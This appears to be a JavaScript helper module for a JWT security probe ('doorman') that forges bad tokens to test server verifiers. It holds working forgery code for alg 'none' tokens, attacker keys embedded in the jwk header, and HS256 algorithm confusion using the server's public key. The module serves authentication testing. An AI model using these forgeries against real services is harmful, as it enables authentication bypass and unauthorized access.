// Minimal JWT helpers for building deliberately bad tokens. No dependencies.
import { generateKeyPairSync, sign, verify, createHmac, createPublicKey, randomBytes } from 'node:crypto';

export const b64url = (buf) => Buffer.from(buf).toString('base64url');
const enc = (obj) => b64url(JSON.stringify(obj));

export const ALGS = ['RS256', 'ES256', 'EdDSA'];
export function makeKeyPair(alg) {
  if (alg === 'ES256') return generateKeyPairSync('ec', { namedCurve: 'P-256' });
  if (alg === 'EdDSA') return generateKeyPairSync('ed25519');
  return generateKeyPairSync('rsa', { modulusLength: 2048 });
}
const hashFor = (alg) => (alg === 'EdDSA' ? null : 'sha256');
const keyFor = (alg, key) => (alg === 'ES256' ? { key, dsaEncoding: 'ieee-p1363' } : key);
export const signData = (alg, data, key) => b64url(sign(hashFor(alg), Buffer.from(data), keyFor(alg, key)));
export const verifyData = (alg, data, key, sig) => verify(hashFor(alg), Buffer.from(data), keyFor(alg, key), Buffer.from(sig, 'base64url'));

export function decodeJwt(token) {
  try {
    const [h, p] = String(token).split('.');
    if (!h || !p) return null;
    return {
      header: JSON.parse(Buffer.from(h, 'base64url').toString('utf8')),
      payload: JSON.parse(Buffer.from(p, 'base64url').toString('utf8')),
    };
  } catch {
    return null;
  }
}

const now = () => Math.floor(Date.now() / 1000);

// Forged tokens copy the real token's claims when one is available, so the only thing
// wrong with them is the signature. Otherwise they use the advertised issuer and resource.
function claims({ issuer, audience, scope, expOffset = 3600 }) {
  return {
    iss: issuer || 'https://doorman.invalid/',
    sub: 'doorman-probe', // never copied from a real token, so forged tokens are safe to show in reports
    aud: audience,
    iat: now() - 60,
    exp: now() + expOffset,
    scope: scope || 'doorman:probe',
    jti: b64url(randomBytes(12)),
  };
}

// alg "none": no signature at all.
export function forgeNoneToken(opts) {
  return `${enc({ alg: 'none', typ: 'JWT' })}.${enc(claims(opts))}.`;
}

// Signed with a freshly generated key that is embedded in the jwk header.
// A server that trusts header keys will accept it. Uses the same alg as real tokens so a server
// that pins its algorithm doesn't turn this away for the wrong reason.
export function forgeEmbeddedJwkToken({ alg = 'RS256', ...opts }) {
  const { publicKey, privateKey } = makeKeyPair(alg);
  const header = { alg, typ: 'at+jwt', kid: 'doorman-attacker', jwk: publicKey.export({ format: 'jwk' }) };
  const data = `${enc(header)}.${enc(claims(opts))}`;
  return `${data}.${signData(alg, data, privateKey)}`;
}

// HS256 token whose HMAC secret is the server's own public key in PEM form.
// Vulnerable verifiers pass the public key straight to an HMAC check when the header says HS256.
export function forgeAlgConfusionTokens(jwk, opts) {
  const key = createPublicKey({ key: jwk, format: 'jwk' });
  const pems = [
    key.export({ type: 'spki', format: 'pem' }),
    ...(jwk.kty === 'RSA' ? [key.export({ type: 'pkcs1', format: 'pem' })] : []),
  ];
  return pems.map((pem) => {
    const header = { alg: 'HS256', typ: 'JWT' };
    if (jwk.kid) header.kid = jwk.kid;
    const data = `${enc(header)}.${enc(claims(opts))}`;
    return `${data}.${b64url(createHmac('sha256', pem).update(data).digest())}`;
  });
}

export function garbageToken() {
  return `doorman-${randomBytes(24).toString('hex')}`;
}

export function malformedToken() {
  return 'eyJhbGciOi.%%%not-base64%%%.???';
}
